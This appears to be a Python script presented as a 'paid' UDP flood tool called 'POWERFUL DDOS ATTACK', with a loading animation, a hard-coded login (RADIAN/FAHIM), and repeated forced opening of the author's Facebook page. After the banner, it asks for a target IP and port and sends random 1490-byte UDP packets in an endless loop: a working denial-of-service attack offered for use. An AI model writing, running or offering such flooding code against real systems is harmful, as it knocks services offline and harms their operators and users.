import os
import sys
import time

def slow(ab):
	for c in ab:
		sys.stdout.write(c)
		sys.stdout.flush()
		time.sleep(0.1)

os.system("clear")

print("\n\n\n")
slow("		System Loading....")

print("\n\n\n")
time.sleep(3)

os.system("clear")
print("\n\n\n")
slow("		\33[1;32mSuccessfully Loaded...\33[0m")


print("\n\n\n")
time.sleep(3)
#os.system("clear")

os.system('xdg-open https://m.facebook.com/fahim.bhai.RQ')
name=input("	Enter Your Name: \33[1;32m")

slow("	\33[1;33mWELCOME \33[1;32m"+name+" \33[1;33mTO THE WORLD OF RADIAN QUADRO")

print("\n")
os.system("clear")

attemps = 0 
while attemps < 12345677901: 
    username = input('\033[1;32mENTER USERNAME : ') 
    password = input('\033[1;33mENTER PASSWORD : ') 
 
    if username == 'RADIAN' and password == 'FAHIM': 
        print(' \033[0;92mYou Have Successfully Logged in.') 
        os.system('xdg-open https://www.facebook.com/fahim.bhai.RQ') 
        break 
    else: 
        print(' Incorrect Pass Please Try Again') 
        os.system('xdg-open https://www.facebook.com/fahim.bhai.RQ') 
        attemps += 1 
        continue 
os.system('clear') 

print("""\33[1;31m		
▗▄▄▖  ▗▄▖ ▗▄▄▄ ▗▄▄▄▖ ▗▄▖ ▗▖  ▗▖    
▐▌ ▐▌▐▌ ▐▌▐▌  █  █  ▐▌ ▐▌▐▛▚▖▐▌    
▐▛▀▚▖▐▛▀▜▌▐▌  █  █  ▐▛▀▜▌▐▌ ▝▜▌    
▐▌ ▐▌▐▌ ▐▌▐▙▄▄▀▗▄█▄▖▐▌ ▐▌▐▌  ▐▌    
                                   
                                   
                                   
▗▄▄▄▖ ▗▖ ▗▖ ▗▄▖ ▗▄▄▄ ▗▄▄▖  ▗▄▖     
▐▌ ▐▌ ▐▌ ▐▌▐▌ ▐▌▐▌  █▐▌ ▐▌▐▌ ▐▌    
▐▌ ▐▌ ▐▌ ▐▌▐▛▀▜▌▐▌  █▐▛▀▚▖▐▌ ▐▌    
▐▙▄▟▙▖▝▚▄▞▘▐▌ ▐▌▐▙▄▄▀▐▌ ▐▌▝▚▄▞▘    
                                   
  

\033[93m===============================================================\n\033[0m
\33[1;92m\tCREATED BY   :  RADIAN QUADRO\n
\tON GITHUB    :  RADIANQUADRO\n
\tTOOL VERSION :  PREMIUM\n
\tNETWORK      :  4G,5G\n
\tTOOL STATUS  :  PAID\n
\tTOOL'S NAME  :  POWERFUL  DDOS ATTACK\n
\tFACEBOOK     :  RADIAN QUADRO\n                       
\n\033[93m===============================================================\033[0m\n\n """) 
 

import socket,random

sock = socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
byte_data= random._urandom(1490)

ip = input("🌐\33[1;33mEnter Terget IP: ")
port = int(input("🔐Enter Port: "))
sent=0
#port = 0
while True:
	#port+=1
	sock.sendto(byte_data,(ip,port))
	sent+=1
	
	print(f"💉\33[1;32mSent {sent} packet in {ip} through port {port}")
	print("📢\33[1;35mSay Thanks To RADIAN\n\n")
	if port==65535:
		port=0